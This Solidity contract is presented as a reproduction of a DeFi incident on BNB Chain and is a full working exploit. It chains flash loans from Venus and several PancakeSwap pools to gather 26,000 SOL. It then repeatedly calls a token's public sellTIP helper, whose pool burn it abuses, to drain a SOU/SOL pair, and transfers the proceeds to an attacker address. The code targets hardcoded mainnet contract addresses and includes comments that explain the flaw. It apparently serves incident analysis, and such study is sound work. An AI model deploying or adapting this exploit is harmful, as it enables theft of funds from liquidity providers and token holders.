// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-15 SOLAURUM (SOU) incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: the 26,000 SOL of working
// capital is sourced entirely from real flash loans (Venus + four PancakeSwap V3
// pools + one V2 flash-swap), so the contract starts empty and the SOL left after
// every loan is repaid is the profit.
//
// SOU's public sell helper sellTIP() sells the caller's SOU into the SOU/SOL pair
// and then calls SOU.burnFromPool(), which moves ~94% of the just-sold SOU from
// the pair to 0xdead and syncs the pair. The SOL paid out for the sale is gone
// while the pair's SOU reserve barely changes, so each sell lowers the pair's SOL
// at an almost-unchanged SOU reserve. Buying a little and selling it back through
// the helper, over and over, keeps the attacker's SOL roughly constant while
// compounding the pair's SOU reserve down; once the SOU in hand dwarfs the pair's
// reserve, the final sells take the pair's whole SOL balance.

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IV2Pair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IVToken {
    function mint(uint256 mintAmount) external returns (uint256);
    function borrow(uint256 borrowAmount) external returns (uint256);
    function repayBorrow(uint256 repayAmount) external returns (uint256);
    function redeemUnderlying(uint256 redeemAmount) external returns (uint256);
}

interface IComptroller {
    function enterMarkets(address[] calldata vTokens) external returns (uint256[] memory);
}

interface ISellHelper {
    function sellTIP(uint256 amount) external;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;

    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant SOL = IERC20(0x570A5D26f7765Ecb712C0924E4De545B89fD43dF);
    IERC20 constant SOU = IERC20(0xFF1abf9B7302E7F5A56C97E94335F544F5200Ae9);
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant SOU_SOL_PAIR = 0x1f4496498bc9D81740233B1A5D55d5bEe1516B72;
    ISellHelper constant SELL_HELPER = ISellHelper(0xCB3c6c789f905370cc6ee7D6FCa3600239d06FE5);
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    // Funding legs of the attack transaction, in the order they are opened.
    IV3Pool constant V3_USDT = IV3Pool(0x92b7807bF19b7DDdf89b706143896d05228f3121); // token0 = USDT
    IV3Pool constant V3_SOL_A = IV3Pool(0xbFFEc96e8f3b5058B1817c14E4380758Fada01EF); // token0 = SOL
    IV3Pool constant V3_SOL_B = IV3Pool(0x9F5a0AD81Fe7fD5dFb84EE7A0CFb83967359BD90); // token1 = SOL
    IV3Pool constant V3_SOL_C = IV3Pool(0x1E4600929Edf7F36B4A7eAc4C7571057D82a246c); // token0 = SOL
    IV2Pair constant V2_SOL = IV2Pair(0x5a98daF16469A07484195Db68b52BcFA23aD09bB); // token0 = SOL
    IVToken constant vUSDT = IVToken(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
    IVToken constant vSOL = IVToken(0xBf515bA4D1b52FFdCeaBF20d31D705Ce789F2cEC);
    IComptroller constant VENUS = IComptroller(0xfD36E2c2a6789Db23113685031d7F16329158384);

    function run() external payable {
        // Bootstrap the whole attack with a 600k USDT flash loan; the nested callbacks
        // gather 26,000 SOL, drain the pair, and repay every loan in reverse order.
        V3_USDT.flash(address(this), 600_000 ether, 0, "");

        // Everything is repaid; what is left on this contract is pure profit.
        uint256 solProfit = SOL.balanceOf(address(this));
        SOL.transfer(ATTACKER, solProfit);
        uint256 usdtProfit = USDT.balanceOf(address(this));
        if (usdtProfit > 0) {
            USDT.transfer(ATTACKER, usdtProfit);
        }
    }

    // PancakeSwap V3 flash callback: the four V3 legs are told apart by the calling pool.
    function pancakeV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata) external {
        if (msg.sender == address(V3_USDT)) {
            // Supply the 600k USDT to Venus and borrow 8,000 SOL against it.
            USDT.approve(address(vUSDT), type(uint256).max);
            require(vUSDT.mint(600_000 ether) == 0, "Venus mint failed");
            address[] memory markets = new address[](1);
            markets[0] = address(vUSDT);
            VENUS.enterMarkets(markets);
            require(vSOL.borrow(8000 ether) == 0, "Venus borrow failed");

            V3_SOL_A.flash(address(this), 8000 ether, 0, "");

            SOL.approve(address(vSOL), type(uint256).max);
            require(vSOL.repayBorrow(8000 ether) == 0, "Venus repay failed");
            require(vUSDT.redeemUnderlying(600_000 ether) == 0, "Venus redeem failed");
            // 2 SOL are sold to cover the USDT flash fee.
            address[] memory path = new address[](3);
            path[0] = address(SOL);
            path[1] = WBNB;
            path[2] = address(USDT);
            SOL.approve(address(ROUTER), type(uint256).max);
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(2 ether, 0, path, address(this), block.timestamp);
            USDT.transfer(address(V3_USDT), 600_000 ether + fee0);
        } else if (msg.sender == address(V3_SOL_A)) {
            V3_SOL_B.flash(address(this), 0, 5000 ether, "");
            SOL.transfer(address(V3_SOL_A), 8000 ether + fee0);
        } else if (msg.sender == address(V3_SOL_B)) {
            V3_SOL_C.flash(address(this), 3500 ether, 0, "");
            SOL.transfer(address(V3_SOL_B), 5000 ether + fee1);
        } else if (msg.sender == address(V3_SOL_C)) {
            // All 26,000 SOL are in hand once this V2 flash-swap opens; drain the pair in its callback.
            V2_SOL.swap(1500 ether, 0, address(this), hex"01");
            SOL.transfer(address(V3_SOL_C), 3500 ether + fee0);
        } else {
            revert("unknown pool");
        }
    }

    // PancakeSwap V2 flash-swap callback: all 26,000 SOL are in hand here.
    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == address(V2_SOL), "only the V2 pair");
        _drainPair();
        // 1,500 SOL plus the 0.25% swap fee.
        SOL.transfer(address(V2_SOL), uint256(1500 ether) * 10_000 / 9975 + 1);
    }

    // Own strategy, computed from live balances, not the attacker's hardcoded amounts:
    //   - a buy on the pair leaves the buyer about 4% of the SOU that leaves the pair, the rest is burned or taxed,
    //     so a buy shrinks the pair's SOU reserve without touching the SOU the buyer already holds;
    //   - a sellTIP() sells into the pair and then burns about 94% of the sold SOU from the pair, so the SOL paid
    //     out is gone while the pair's SOU reserve barely grows.
    // Selling a little and buying back with the SOL just received keeps the SOL where it was, costs few SOU, and
    // cuts the pair's SOU reserve ~15% each round. After 60 rounds the SOU in hand is thousands of times the pair's
    // reserve, and selling it takes the pair's SOL.
    function _drainPair() internal {
        SOL.approve(address(ROUTER), type(uint256).max);
        SOU.approve(address(SELL_HELPER), type(uint256).max);

        _buy(SOL.balanceOf(address(this)));

        for (uint256 i = 0; i < 60; i++) {
            uint256 solBefore = SOL.balanceOf(address(this));
            // VULN: each sellTIP() burns ~94% of the sold SOU from the pair via SOU.burnFromPool(), draining the
            // pair's SOL while leaving its SOU reserve almost unchanged.
            SELL_HELPER.sellTIP(SOU.balanceOf(SOU_SOL_PAIR) / 5);
            _buy(SOL.balanceOf(address(this)) - solBefore);
        }

        // Sell what is left, half of it at a time, into the now badly imbalanced pair.
        for (uint256 i = 0; i < 8; i++) {
            uint256 left = SOU.balanceOf(address(this));
            SELL_HELPER.sellTIP(i == 7 ? left : left / 2);
        }
    }

    function _buy(uint256 solIn) internal {
        address[] memory path = new address[](2);
        path[0] = address(SOL);
        path[1] = address(SOU);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(solIn, 0, path, address(this), block.timestamp);
    }
}
